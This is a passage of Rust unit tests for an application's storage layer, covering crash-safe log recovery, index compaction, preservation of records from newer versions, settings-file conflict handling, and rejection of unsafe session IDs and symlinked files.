        log.append(&[serde_json::to_value(&first).unwrap(), unknown]).unwrap();
        let original = fs::read(&path).unwrap();
        assert_eq!(try_read_records(&path).unwrap(), std::slice::from_ref(&first));
        assert!(store.open_session("s1").is_err());
        assert_eq!(fs::read(&path).unwrap(), original);
        log.append(&[text(2, "readable again")]).unwrap();
        let (_, read) = store.open_session("s1").unwrap();
        assert_eq!(read, [first, text(2, "readable again")]);
        log.append(&[text(u64::MAX, "no room for another sequence number")]).unwrap();
        assert!(store.open_session("s1").is_err());
    }

    #[test]
    fn refusing_a_newer_history_never_repairs_its_trailer_in_place() {
        let dir = temp_dir("future-trailer");
        let store = Store::open(&dir).unwrap();
        let path = store.session_log("s1");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        log.append(&[serde_json::to_value(text(0, "earlier")).unwrap(), from_the_future(&text(1, "newer"), "agent_text")]).unwrap();
        drop(log);
        OpenOptions::new().append(true).open(&path).unwrap().write_all(b"future trailer").unwrap();
        let original = fs::read(&path).unwrap();
        assert!(store.open_session("s1").is_err());
        assert_eq!(fs::read(&path).unwrap(), original);
        assert!(!path.with_extension("log.corrupt").exists());
    }

    #[test]
    fn a_read_only_transcript_distinguishes_absence_from_an_unreadable_or_partly_written_file() {
        let dir = temp_dir("readonly-history");
        let path = dir.join("s.log");
        assert!(try_read_records(&path).unwrap().is_empty());
        assert!(!path.exists());
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        assert!(try_read_records(&dir).is_err());
        log.append(&[text(0, "question")]).unwrap();
        drop(log);
        OpenOptions::new().append(true).open(&path).unwrap().write_all(&[1, 2]).unwrap();
        let bytes = fs::read(&path).unwrap();
        assert_eq!(try_read_records(&path).unwrap(), [text(0, "question")]);
        assert_eq!(fs::read(&path).unwrap(), bytes);
        assert!(!dir.join("s.log.corrupt").exists());
    }

    #[test]
    fn a_failed_companion_write_rolls_back_the_project_append() {
        let (mut store, _, project) = store_with_project("settings-rollback");
        let prior = Project { path: project.clone(), settings: json!({"hibernate_minutes":11}), ..Project::default() };
        store.save_project(prior.clone()).unwrap();
        let index = store.root.join("index.log");
        let bytes = fs::read(&index).unwrap();
        let update = Project { settings: json!({"hibernate_minutes": 17}), ..prior.clone() };
        assert!(store.write_project(update.clone(), || Err("Storage full.".to_string())).is_err());
        assert_eq!(store.project(&project).unwrap(), prior);
        assert_eq!(fs::read(&index).unwrap(), bytes);
        store.save_project(update.clone()).unwrap();
        assert_eq!(Store::open(&store.root).unwrap().project(&project).unwrap(), update);
    }

    #[test]
    fn an_unrecognized_log_format_is_never_truncated() {
        let dir = temp_dir("future-format");
        fs::create_dir_all(&dir).unwrap();
        let newer = b"ADE\x03\x00\x00\x00more recent storage format";
        let path = dir.join("index.log");
        fs::write(&path, newer).unwrap();
        let opened = Store::open(&dir);
        assert_eq!(fs::read(&path).unwrap(), newer);
        assert!(opened.is_err());
        assert!(!dir.join("index.log.corrupt").exists());
        fs::remove_file(&path).unwrap();
        let store = Store::open(&dir).unwrap();
        let session = store.session_log("s1");
        fs::create_dir_all(session.parent().unwrap()).unwrap();
        fs::write(&session, newer).unwrap();
        assert!(store.open_session("s1").is_err());
        assert_eq!(fs::read(session).unwrap(), newer);
    }

    #[test]
    fn a_second_recovery_keeps_both_originals_and_the_last_complete_write() {
        let dir = temp_dir("two-recoveries");
        let path = dir.join("s.log");
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        let first = text(0, "before the crash");
        log.append(std::slice::from_ref(&first)).unwrap();
        drop(log);
        let interrupt = |suffix: &[u8]| {
            OpenOptions::new().append(true).open(&path).unwrap().write_all(suffix).unwrap();
            fs::read(&path).unwrap()
        };
        let before = interrupt(&[1, 2]);
        let (mut log, records) = Log::open::<Record>(&path).unwrap();
        assert_eq!(records.as_slice(), std::slice::from_ref(&first));
        let second = text(1, "after the crash");
        log.append(std::slice::from_ref(&second)).unwrap();
        drop(log);
        let after = interrupt(&[3, 4, 5]);
        let (_, records) = Log::open::<Record>(&path).unwrap();
        assert_eq!(records, [first.clone(), second]);
        assert_eq!(fs::read(dir.join("s.log.corrupt")).unwrap(), before);
        assert_eq!(fs::read(dir.join("s.log.corrupt.1")).unwrap(), after);

        let restored = dir.join("restored.log");
        fs::copy(dir.join("s.log.corrupt"), &restored).unwrap();
        assert_eq!(Log::open::<Record>(&restored).unwrap().1, [first]);
    }

    #[test]
    fn failed_backup_leaves_the_log_untouched() {
        let dir = temp_dir("failed-backup");
        // The log's component fits. Appending ".corrupt" would exceed the 255-byte limit.
        let path = dir.join("s".repeat(252));
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        log.append(&[text(0, "before")]).unwrap();
        drop(log);
        OpenOptions::new().append(true).open(&path).unwrap().write_all(&[1, 2, 3]).unwrap();
        let original = fs::read(&path).unwrap();
        assert!(Log::open::<Record>(&path).is_err());
        assert_eq!(fs::read(&path).unwrap(), original);
    }

    #[test]
    fn compaction_keeps_index_records_this_build_cannot_read() {
        let dir = temp_dir("index-unknown");
        let (mut log, _) = Log::open::<serde_json::Value>(&dir.join("index.log")).unwrap();
        let future = from_the_future(&SessionMeta { id: "new".into(), section: Section::Snoozed, ..SessionMeta::default() }, "snoozed");
        log.append(std::slice::from_ref(&future)).unwrap();
        drop(log);
        let mut store = Store::open(&dir).unwrap();
        assert!(store.sessions().is_empty());
        for updated in 0..10 {
            store.save_session(SessionMeta { id: "a".into(), updated, ..SessionMeta::default() }).unwrap();
        }
        assert!(store.written < 10, "the index was compacted");
        let (_, read) = Log::open::<serde_json::Value>(&dir.join("index.log")).unwrap();
        assert!(read.contains(&future));
    }

    #[test]
    fn a_foreign_private_marker_survives_compaction_without_exposing_a_public_revision() {
        let dir = temp_dir("private-index-marker");
        let path = dir.join("index.log");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        let hidden = json!({"id":"secret","private":true,"title":"Hidden"});
        log.append(&[json!({"id":"secret","title":"Old"}), hidden.clone(), json!({"id":"visible","private":false})]).unwrap();
        drop(log);
        for _ in 0..2 {
            let mut store = Store::open(&dir).unwrap();
            assert!(store.session("secret").is_none());
            assert!(store.session("visible").is_some());
            assert!(store.save_session(SessionMeta { id: "secret".into(), ..SessionMeta::default() }).is_err());
            assert!(store.open_session("secret").is_err());
            assert!(store.delete_session("secret").is_err());
            store.compact().unwrap();
        }
        let (_, records) = Log::open::<Value>(&path).unwrap();
        assert!(records.contains(&hidden));
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_newer_incompatible_record_never_resurrects_a_stale_session_project_or_layout() {
        let dir = temp_dir("incompatible-over-old");
        let path = dir.join("index.log");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        let newer =
            [json!({"id":"s","section":"future","draft":"new draft"}), json!({"kind":"project","path":"/p","name":{"localized":"new name"}}), json!({"kind":"layout","workspaces":[{"version":14}]})];
        log.append(&[json!({"id":"s","title":"old"}), json!({"kind":"project","path":"/p","name":"old"}), json!({"kind":"layout","dock":{"version":1}})]).unwrap();
        log.append(&newer).unwrap();
        drop(log);
        for _ in 0..2 {
            let mut store = Store::open(&dir).unwrap();
            let before = fs::read(&path).unwrap();
            assert!(store.session("s").is_none());
            assert!(store.project("/p").is_none());
            assert!(store.layout().is_none());
            assert!(store.save_session(SessionMeta { id: "s".into(), ..SessionMeta::default() }).is_err());
            assert!(store.open_session("s").is_err());
            assert!(!store.session_log("s").exists());
            assert!(store.delete_session("s").is_err());
            assert!(store.save_project(Project { path: "/p".into(), ..Project::default() }).is_err());
            assert!(store.set_key(Some("/p"), &["enter_sends"], Some(json!(false))).is_err());
            assert!(store.change_settings(Some("/p"), |settings| settings.enter_sends = !settings.enter_sends).is_err());
            assert!(!dir.join("settings.json").exists(), "an unreadable project must not redirect a change to device settings");
            assert!(store.save_layout(json!({"version":2})).is_err());
            assert_eq!(fs::read(&path).unwrap(), before);
            store.save_session(SessionMeta { id: "editable".into(), ..SessionMeta::default() }).unwrap();
            store.compact().unwrap();
            let (_, read) = Log::open::<Value>(&path).unwrap();
            assert_eq!(read.iter().rfind(|row| row["id"] == "s"), Some(&newer[0]));
            assert_eq!(read.iter().rfind(|row| row["kind"] == "project"), Some(&newer[1]));
            assert_eq!(read.iter().rfind(|row| row["kind"] == "layout"), Some(&newer[2]));
            let original = framed(&payloads(&newer).unwrap());
            assert!(fs::read(&path).unwrap().windows(original.len()).any(|bytes| bytes == original));
        }
    }

    #[test]
    fn a_later_compatible_index_record_stays_editable_after_a_downgrade_and_upgrade() {
        let dir = temp_dir("compatible-over-old");
        let path = dir.join("index.log");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        log.append(&[json!({"id":"s","section":"future"}), json!({"id":"s","title":"back"})]).unwrap();
        drop(log);
        let mut store = Store::open(&dir).unwrap();
        let mut session = store.session("s").unwrap();
        assert_eq!(session.title, "back");
        session.title = "edited".into();
        store.save_session(session).unwrap();
        store.compact().unwrap();
        let reopened = Store::open(&dir).unwrap();
        assert_eq!(reopened.session("s").unwrap().title, "edited");
    }

    #[test]
    fn editing_then_compacting_keeps_newer_session_project_and_wake_fields() {
        let dir = temp_dir("future-fields");
        let path = dir.join("index.log");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        let feature = json!({"selections": [7, 8], "theme": null});
        let project = json!({"kind": "project", "path": "/p", "settings": {"worktree": {"strategy": "nested"}}, "custom": feature});
        let session = json!({"id": "s1", "project": "/p", "cwd": "/p/w", "future": feature, "wake": {"branch": "main", "reaction": feature}});
        log.append(&[project, session, json!({"id": "s10", "future": false})]).unwrap();
        drop(log);
        let mut store = Store::open(&dir).unwrap();
        store.set_key(Some("/p"), &["worktree", "branchPrefix"], Some(json!("test/"))).unwrap();
        for i in 0..15 {
            let mut session = store.session("s1").unwrap();
            session.title = format!("Title {i}");
            session.wake.as_mut().unwrap().waiting = "review".into();
            store.save_session(session).unwrap();
        }
        drop(store);
        let (_, records) = Log::open::<Value>(&path).unwrap();
        assert!(records.len() < 15);
        let find = |key: &str, id: &str| records.iter().rfind(|item| item[key] == id).unwrap();
        let project = find("path", "/p");
        assert_eq!(project["custom"], feature);
        assert_eq!(project["settings"]["worktree"], json!({"strategy": "nested", "branchPrefix": "test/"}));
        let session = find("id", "s1");
        assert_eq!(session["future"], feature);
        assert_eq!(session["wake"]["reaction"], feature);
        assert_eq!(session["wake"]["waiting"], "review");
        assert_eq!(find("id", "s10")["future"], false);
    }

    #[test]
    fn a_rebuilt_project_or_session_cannot_discard_unknown_fields() {
        let dir = temp_dir("rebuilt-fields");
        let mut store = Store::open(&dir).unwrap();
        let extra = json!({"future":{"tabs":["one","two"]}});
        store.save_session(serde_json::from_value(json!({"id":"s","opaque":extra})).unwrap()).unwrap();
        store.save_project(serde_json::from_value(json!({"kind":"project","path":"/p","opaque":extra})).unwrap()).unwrap();
        store.save_session(SessionMeta { id: "s".into(), title: "Updated".into(), ..SessionMeta::default() }).unwrap();
        store.save_project(Project { path: "/p".into(), name: "Updated".into(), ..Project::default() }).unwrap();
        store.compact().unwrap();
        let reopened = Store::open(&dir).unwrap();
        assert_eq!(reopened.session("s").unwrap().extra.get("opaque"), Some(&extra));
        assert_eq!(reopened.project("/p").unwrap().extra.get("opaque"), Some(&extra));
    }

    #[test]
    fn an_unknown_session_is_not_deleted_by_a_stale_request() {
        let dir = temp_dir("missing-id");
        let mut store = Store::open(&dir).unwrap();
        store.open_session("other").unwrap().0.append(&[text(0, "from a different window")]).unwrap();
        assert!(store.delete_session("other").is_err());
        assert_eq!(read_records(&store.session_log("other")), [text(0, "from a different window")]);
    }

    #[test]
    fn a_new_index_kind_is_never_an_empty_or_duplicate_session() {
        let dir = temp_dir("future-kind");
        let path = dir.join("index.log");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        let newer = [
            json!({"kind": "host", "name": "local"}),
            json!({"kind": "model", "id": "s1", "name": "local"}),
            json!({"kind": "project", "id": "s1", "newPath": "/future"}),
            json!({"id": ""}),
            json!({"format": 99}),
        ];
        log.append(&[json!({"id": "s1", "title": "Original"})]).unwrap();
        log.append(&newer).unwrap();
        drop(log);
        let mut store = Store::open(&dir).unwrap();
        assert_eq!(store.sessions().len(), 1);
        assert_eq!(store.session("s1").unwrap().title, "Original");
        for updated in 0..10 {
            store.save_session(SessionMeta { id: "s2".into(), updated, ..SessionMeta::default() }).unwrap();
        }
        drop(store);
        let (_, records) = Log::open::<Value>(&path).unwrap();
        for entry in newer {
            assert!(records.contains(&entry), "{entry}");
        }
    }

    #[test]
    fn a_missing_directory_rejects_an_edit_without_detaching_saved_data() {
        let dir = temp_dir("lost-directory");
        let (root, disk) = (dir.join("app"), dir.join("disk"));
        fs::create_dir_all(&disk).unwrap();
        // Windows moves no folder that holds an open file, so a link to the folder goes, as a disk that is taken out does.
        let attach = || {
            #[cfg(unix)]
            std::os::unix::fs::symlink(&disk, &root).unwrap();
            #[cfg(windows)]
            assert!(std::process::Command::new("cmd").args(["/c", "mklink", "/J"]).args([&root, &disk]).output().unwrap().status.success());
        };
        let detach = || if cfg!(windows) { fs::remove_dir(&root) } else { fs::remove_file(&root) }.unwrap();
        attach();
        let mut store = Store::open(&root).unwrap();
        store.save_session(SessionMeta { id: "s1".into(), title: "before".into(), ..SessionMeta::default() }).unwrap();
        detach();
        let mut edit = store.session("s1").unwrap();
        edit.title = "after".into();
        assert!(store.save_session(edit.clone()).is_err());
        assert!(store.set_key(None, &["enter_sends"], Some(json!(false))).is_err());
        assert!(store.open_session("s1").is_err());
        assert_eq!(store.session("s1").unwrap().title, "before");
        assert!(!root.exists());
        attach();
        assert_eq!(Store::open(&root).unwrap().session("s1").unwrap().title, "before");
        store.save_session(edit).unwrap();
        assert_eq!(Store::open(&root).unwrap().session("s1").unwrap().title, "after");
    }

    #[test]
    fn invalid_session_ids_do_not_name_logs_and_survive_as_opaque_index_records() {
        let dir = temp_dir("unsafe-id");
        let ids = ["", ".", "..", "p/q", "../index", "a\\b", "abc\0def"];
        let path = dir.join("index.log");
        let opaque = ids.map(|id| json!({"id": id, "title": "not a session"}));
        let (mut index, _) = Log::open::<Value>(&path).unwrap();
        index.append(&opaque).unwrap();
        index.append(&[json!({"id":"valid"})]).unwrap();
        drop(index);
        let mut store = Store::open(&dir).unwrap();
        assert_eq!(store.sessions().len(), 1);
        for id in ids {
            assert!(store.open_session(id).is_err());
            assert!(store.save_session(SessionMeta { id: id.into(), ..SessionMeta::default() }).is_err());
            assert!(store.delete_session(id).is_err());
        }
        store.compact().unwrap();
        let (_, saved) = Log::open::<Value>(&path).unwrap();
        for row in opaque {
            assert!(saved.contains(&row));
        }
    }

    #[test]
    fn a_newer_layout_is_not_reset_when_the_window_uses_its_default_layout() {
        let dir = temp_dir("future-layout");
        let path = dir.join("index.log");
        let future = json!({"kind":"layout","id":null,"dock":{"version":99,"panel":"future"},"monitors":[1,2]});
        let (mut index, _) = Log::open::<Value>(&path).unwrap();
        index.append(std::slice::from_ref(&future)).unwrap();
        drop(index);
        let bytes = fs::read(&path).unwrap();
        let mut store = Store::open(&dir).unwrap();
        assert!(store.save_layout(crate::layout::Layout::default().record()).is_err());
        assert_eq!(fs::read(&path).unwrap(), bytes);
        store.compact().unwrap();
        assert_eq!(Log::open::<Value>(&path).unwrap().1, [future]);
    }

    #[test]
    fn a_first_layout_upgrade_keeps_a_restorable_copy_of_the_v1_index() {
        let dir = temp_dir("v1-migration");
        let path = dir.join("index.log");
        let v1 = json!({
            "version": 1, "center": {"panel_name":"TabPanel","info":{"tabs":{"active_index":0}},
            "children":[{"panel_name":"Chat","info":{"panel":null},"children":[],"future":true}]},
            "monitor":{"future":[3,4]}
        });
        let mut store = Store::open(&dir).unwrap();
        store.save_session(SessionMeta { id: "from-v1".into(), ..SessionMeta::default() }).unwrap();
        store.save_layout(v1.clone()).unwrap();
        let original = fs::read(&path).unwrap();
        let upgraded = crate::layout::Layout::read(&v1).unwrap().record();
        store.save_layout(upgraded.clone()).unwrap();
        store.compact().unwrap();
        drop(store);
        assert_eq!(Store::open(&dir).unwrap().layout(), Some(upgraded));
        let copy = dir.join("index.log.pre-migration");
        assert_eq!(fs::read(&copy).unwrap(), original);
        fs::copy(copy, path).unwrap();
        let restored = Store::open(&dir).unwrap();
        assert_eq!(restored.layout(), Some(v1));
        assert!(restored.session("from-v1").is_some());
    }

    #[test]
    fn unknown_layout_metadata_stays_with_its_dock_and_tab_when_tabs_change_order() {
        let dir = temp_dir("layout-fields");
        let mut dock = crate::layout::Layout::default().record();
        dock["layout"]["right"]["node"]["tabs"] = json!([{"kind":"diff"}, {"kind":"files"}]);
        let mut after = dock.clone();
        dock["layout"]["right"]["future"] = json!({"scale":3});
        dock["layout"]["right"]["node"]["tabs"][1]["future"] = json!("files");
        let mut store = Store::open(&dir).unwrap();
        store.save_layout(dock).unwrap();
        after["layout"]["right"]["node"]["tabs"].as_array_mut().unwrap().swap(0, 1);
        store.save_layout(after).unwrap();
        store.compact().unwrap();
        let dock = Store::open(&dir).unwrap().layout().unwrap();
        assert_eq!(dock["layout"]["right"]["future"]["scale"], 3);
        assert_eq!(dock["layout"]["right"]["node"]["tabs"][0]["future"], "files");
        assert!(dock["layout"]["right"]["node"]["tabs"][1].get("future").is_none());
    }

    #[test]
    fn a_thread_that_lost_its_panel_does_not_get_it_back_from_the_layout_before() {
        let dir = temp_dir("layout-panels");
        let layout = |panels: Value| {
            let mut dock = crate::layout::Layout::default().record();
            dock["layout"]["panels"] = panels;
            dock
        };
        let panel = json!({"node":{"kind":"tabs","tabs":[{"kind":"files"}],"active":0},"size":540,"open":true});
        let mut newer = panel.clone();
        newer["future"] = json!(1);
        let mut store = Store::open(&dir).unwrap();
        store.save_layout(layout(json!({"kept": newer, "emptied": panel}))).unwrap();
        store.save_layout(layout(json!({"kept": panel}))).unwrap();
        assert_eq!(store.layout().unwrap()["layout"]["panels"], json!({"kept": newer}));
        store.save_layout(crate::layout::Layout::default().record()).unwrap();
        assert!(Store::open(&dir).unwrap().layout().unwrap()["layout"].get("panels").is_none());
    }

    #[test]
    fn a_layout_with_two_splits_and_a_focused_tab_comes_back_after_a_reopen() {
        let tabs = |active: usize, panels: Vec<Value>| json!({"panel_name": "TabPanel", "info": {"tabs": {"active_index": active}}, "children": panels});
        let tab = |name: &str| json!({"panel_name": name, "info": {"panel": null}, "children": []});
        let terminal = json!({"panel_name": "Terminal", "info": {"panel": {"terminal": "0123-shell-1"}}, "children": []});
        let right = json!({"panel_name": "StackPanel", "info": {"stack": {"sizes": [300.0, 200.0], "axis": 1}}, "children": [tabs(1, vec![tab("Diff"), tab("Files")]), tabs(0, vec![terminal])]});
        let center = json!({"panel_name": "StackPanel", "info": {"stack": {"sizes": [700.0, 500.0], "axis": 0}}, "children": [tabs(0, vec![tab("Chat")]), right]});
        let layout = json!({"version": 1, "center": center, "bottom_dock": {"panel": tabs(0, Vec::new()), "placement": "Bottom", "size": 240.0, "open": false}});
        let dir = temp_dir("layout");
        let mut store = Store::open(&dir).unwrap();
        store.save_session(SessionMeta { id: "a".into(), ..SessionMeta::default() }).unwrap();
        store.save_layout(json!({})).unwrap();
        store.save_layout(layout.clone()).unwrap();
        let store = Store::open(&dir).unwrap();
        assert_eq!(store.layout(), Some(layout));
        assert_eq!(store.sessions().len(), 1, "the layout record read as a session");
    }

    #[test]
    fn a_layout_record_is_no_session_to_a_build_before_it() {
        let record = serde_json::to_value(Layout { kind: LayoutKind::Layout, id: (), dock: json!({}), extra: Map::new() }).unwrap();
        assert!(serde_json::from_value::<SessionMeta>(record.clone()).is_err() && serde_json::from_value::<Project>(record).is_err());
    }

    #[test]
    fn compaction_keeps_the_layout() {
        let dir = temp_dir("layout-compact");
        let mut store = Store::open(&dir).unwrap();
        for version in 0..10 {
            store.save_layout(json!({"version": version})).unwrap();
        }
        assert!(store.written < 10, "the index was compacted");
        assert_eq!(Store::open(&dir).unwrap().layout().and_then(|layout| layout["version"].as_u64()), Some(9));
    }

    #[test]
    fn the_index_keeps_the_last_write_and_compacts() {
        let dir = temp_dir("index");
        let mut store = Store::open(&dir).unwrap();
        for updated in 0..20 {
            store.save_session(SessionMeta { id: "a".into(), title: format!("v{updated}"), updated, ..SessionMeta::default() }).unwrap();
        }
        store.save_session(SessionMeta { id: "b".into(), updated: 30, ..SessionMeta::default() }).unwrap();
        let store = Store::open(&dir).unwrap();
        let sessions = store.sessions();
        assert_eq!(sessions.iter().map(|session| session.id.as_str()).collect::<Vec<_>>(), ["b", "a"]);
        assert_eq!(sessions[1].title, "v19");
        assert!(store.written <= 4 * 2);
    }

    #[test]
    fn an_open_transcript_cannot_be_deleted_under_a_writer() {
        let dir = temp_dir("busy-transcript");
        let mut store = Store::open(&dir).unwrap();
        store.save_session(SessionMeta { id: "busy".into(), ..SessionMeta::default() }).unwrap();
        let path = store.session_log("busy");
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, framed(&[br#"{"seq":1,"at":1,"event":{"type":"future"}}"#.to_vec()])).unwrap();
        let before = fs::read(&path).unwrap();
        let writer = File::open(&path).unwrap();
        let lock = writing(&writer, &path).unwrap();
        assert!(store.delete_session("busy").is_err());
        assert_eq!(fs::read(&path).unwrap(), before);
        assert!(Store::open(&dir).unwrap().session("busy").is_some());
        drop(lock);
        store.delete_session("busy").unwrap();
        assert!(!path.exists());
    }

    #[test]
    fn a_deleted_session_leaves_the_index_and_its_log() {
        let dir = temp_dir("delete");
        let mut store = Store::open(&dir).unwrap();
        for id in ["a", "b"] {
            store.save_session(SessionMeta { id: id.into(), ..SessionMeta::default() }).unwrap();
            store.open_session(id).unwrap().0.append(&[text(0, "x")]).unwrap();
        }
        store.delete_session("a").unwrap();
        assert!(!dir.join("sessions/a.log").exists() && dir.join("sessions/b.log").exists());
        let sessions = Store::open(&dir).unwrap().sessions();
        assert_eq!(sessions.iter().map(|session| session.id.as_str()).collect::<Vec<_>>(), ["b"]);
    }

    /// A store in a fresh directory and a project folder next to it.
    fn store_with_project(name: &str) -> (Store, PathBuf, String) {
        let dir = temp_dir(name);
        let project = dir.join("repo");
        fs::create_dir_all(&project).unwrap();
        let path = project.to_string_lossy().into_owned();
        (Store::open(&dir).unwrap(), project, path)
    }

    #[test]
    fn removing_onepassword_clears_device_references_in_one_edit() {
        let (mut store, _, project) = store_with_project("onepassword-clear");
        let value = serde_json::json!({"TOKEN":"op://work/app/key","NAME":"user","ALT":"keychain:stored"});
        store.set_key(None, &["agents", "A", "env"], Some(value.clone())).unwrap();
        store.set_key(Some(&project), &["agents", "A", "env"], Some(value.clone())).unwrap();
        store.set_key(None, &["textGenerators", "items"], Some(serde_json::json!([{"id":"abc","credential":{"reference":"op://work/model/key"}}]))).unwrap();
        store.set_key(None, &["cloudSpeechCredentials"], Some(serde_json::json!({"xai":"op://work/xai/key","openai":"keychain:agent-voice-openai"}))).unwrap();
        store.set_onepassword(Some("service")).unwrap();
        assert_eq!(store.layers("").user["secretProviders"]["onepassword"], "service");
        store.set_onepassword(None).unwrap();
        let layers = store.layers(&project);
        assert!(layers.user["secretProviders"]["onepassword"].is_null());
        assert_eq!(layers.user["agents"]["A"]["env"], serde_json::json!({"NAME":"user","ALT":"keychain:stored"}));
        assert_eq!(layers.project["agents"]["A"]["env"], value);
        assert_eq!(layers.user["textGenerators"]["items"], serde_json::json!([{"id":"abc"}]));
        assert_eq!(layers.user["cloudSpeechCredentials"], serde_json::json!({"openai":"keychain:agent-voice-openai"}));
        fs::remove_dir_all(store.root.clone()).unwrap();
    }

    #[test]
    fn a_stale_temporary_file_is_not_overwritten_by_the_next_save_or_compaction() {
        let dir = temp_dir("leftover-temp");
        let mut store = Store::open(&dir).unwrap();
        let settings_temp = dir.join("settings.json.tmp");
        let index_temp = dir.join("index.log.tmp");
        fs::write(&settings_temp, "recovery data").unwrap();
        fs::write(&index_temp, "previous index").unwrap();
        store.set_key(None, &["enter_sends"], Some(json!(false))).unwrap();
        store.compact().unwrap();
        assert_eq!(fs::read_to_string(settings_temp).unwrap(), "recovery data");
        assert_eq!(fs::read_to_string(index_temp).unwrap(), "previous index");
        assert!(!Store::open(&dir).unwrap().settings(None).enter_sends);
    }

    #[test]
    fn a_read_only_settings_file_is_not_replaced_in_a_writable_directory() {
        let dir = temp_dir("readonly-settings");
        let path = dir.join("settings.json");
        let mut store = Store::open(&dir).unwrap();
        store.set_key(None, &["hibernate_minutes"], Some(json!(75))).unwrap();
        let before = fs::read(&path).unwrap();
        let permissions = fs::metadata(&path).unwrap().permissions();
        let mut protected = permissions.clone();
        protected.set_readonly(true);
        fs::set_permissions(&path, protected).unwrap();
        assert!(store.set_key(None, &["hibernate_minutes"], Some(json!(90))).is_err());
        assert_eq!(fs::read(&path).unwrap(), before);
        assert!(fs::metadata(&path).unwrap().permissions().readonly());
        assert_eq!(store.settings(None).hibernate_minutes, 75);
        fs::set_permissions(&path, permissions).unwrap();
        store.set_key(None, &["hibernate_minutes"], Some(json!(90))).unwrap();
        assert_eq!(Store::open(&dir).unwrap().settings(None).hibernate_minutes, 90);
    }

    #[cfg(unix)]
    #[test]
    fn a_symlink_is_never_replaced_or_followed_when_saving_private_data() {
        let dir = temp_dir("settings-link");
        let mut store = Store::open(&dir).unwrap();
        let path = dir.join("settings.json");
        let managed = dir.join("managed.json");
        fs::write(&managed, b"{}").unwrap();
        std::os::unix::fs::symlink(&managed, &path).unwrap();
        assert!(store.set_key(None, &["hibernate_minutes"], Some(json!(90))).is_err());
        assert_eq!(fs::read_link(&path).unwrap(), managed);
        assert_eq!(fs::read(&managed).unwrap(), b"{}");
        fs::remove_file(&managed).unwrap();
        assert!(write_json(&path, &json!({})).is_err());
        assert_eq!(fs::read_link(&path).unwrap(), managed);
        assert!(!managed.exists());
    }

    #[test]
    fn a_full_device_mid_write_preserves_the_previous_settings_and_allows_a_retry() {
        let dir = temp_dir("full");
        fs::create_dir_all(&dir).unwrap();
        let path = dir.join("settings.json");
        let prior = br#"{"unknown":{"keep":true}}"#;
        fs::write(&path, prior).unwrap();
        let result = replace(&path, |file| {
            file.write_all(b"{\"partial\":")?;
            Err(io::Error::from(io::ErrorKind::StorageFull))
        });
        assert!(result.unwrap_err().contains("original is unchanged"));
        assert_eq!(fs::read(&path).unwrap(), prior);
        assert_eq!(fs::read_dir(&dir).unwrap().count(), 1);
        write_json(&path, &json!({"retry": true})).unwrap();
        assert_eq!(read_json::<Value>(&path).unwrap(), Some(json!({"retry": true})));
    }

    #[test]
    fn a_failed_rename_cleans_up_only_its_own_temporary_file() {
        let dir = temp_dir("rename-failed");
        let target = dir.join("unwritable.json");
        fs::create_dir_all(&target).unwrap();
        assert!(write_json(&target, &json!({"draft": "private"})).is_err());
        assert_eq!(fs::read_dir(&dir).unwrap().count(), 1);
        assert!(target.is_dir());
    }

    #[test]
    #[cfg(unix)]
    fn a_duplicated_descriptor_does_not_keep_an_edit_locked_after_its_guard_drops() {
        let dir = temp_dir("inherited-lock");
        fs::create_dir_all(&dir).unwrap();
        let path = dir.join("keybindings.json");
        let guard = edit_guard(&path).unwrap();
        let inherited = guard.0.try_clone().unwrap();
        assert!(edit_guard(&path).is_err());
        drop(guard);
        let _next = edit_guard(&path).unwrap();
        drop(inherited);
    }

    #[test]
    fn a_stale_bulk_settings_change_cannot_overwrite_a_different_choice_in_the_same_field() {
        let dir = temp_dir("competing-settings");
        let path = dir.join("settings.json");
        let mut first = Store::open(&dir).unwrap();
        let mut other = Store::open(&dir).unwrap();
        first.change_settings(None, |settings| settings.hibernate_minutes = 75).unwrap();
        let prior = fs::read(&path).unwrap();
        let result = other.change_settings(None, |settings| {
            settings.hibernate_minutes = 45;
            settings.enter_sends = false;
        });
        assert!(result.unwrap_err().contains("outside this window"));
        assert_eq!(fs::read(&path).unwrap(), prior);
        assert!(other.settings(None).enter_sends);
        other.change_settings(None, |settings| settings.hibernate_minutes = 75).unwrap();
        assert_eq!(other.settings(None).hibernate_minutes, 75);
    }

    #[test]
    fn a_competing_external_edit_is_detected_before_replacing_the_settings_file() {
        let dir = temp_dir("external-settings");
        let path = dir.join("settings.json");
        let mut store = Store::open(&dir).unwrap();
        let external = json!({"hibernate_minutes": 75, "future": {"extra": true}});
        let result = store.update_user(None, |_, user| {
            *user = json!({"enter_sends":false});
            write_json(&path, &external)
        });
        assert!(result.unwrap_err().contains("outside this window"));
        assert_eq!(read_json::<Value>(&path).unwrap().unwrap(), external);
        assert!(store.settings(None).enter_sends);
    }

    #[test]
    fn two_settings_writers_keep_independent_changes_and_opaque_nested_values() {
        let dir = temp_dir("concurrent-settings");
        let path = dir.join("settings.json");
        let mut first = Store::open(&dir).unwrap();
        let mut second = Store::open(&dir).unwrap();
        first.set_key(None, &["notifications", "new_setting"], Some(json!({"keep":[1,2]}))).unwrap();
        second.change_settings(None, |settings| settings.enter_sends = false).unwrap();
        first.set_key(None, &["hibernate_minutes"], Some(json!(27))).unwrap();
        let written = read_json::<Value>(&path).unwrap().unwrap();
        assert_eq!(written, json!({"notifications":{"new_setting":{"keep":[1,2]}}, "enter_sends":false, "hibernate_minutes":27}));
        let amended = json!({"notifications":{"newer":{"keep":true}}, "enter_sends":false, "hibernate_minutes":27});
        write_json(&path, &amended).unwrap();
        second.set_key(None, &["keep_awake"], Some(json!(true))).unwrap();
        assert_eq!(read_json::<Value>(&path).unwrap().unwrap()["notifications"], amended["notifications"]);
        first.change_settings(None, |settings| settings.worktree.branch_prefix = "team/".into()).unwrap();
        second.change_settings(None, |settings| settings.worktree.start_from = Some("main".into())).unwrap();
        let settings = Store::open(&dir).unwrap().settings(None);
        assert_eq!(settings.worktree.branch_prefix, "team/");
        assert_eq!(settings.worktree.start_from.as_deref(), Some("main"));
    }

    #[test]
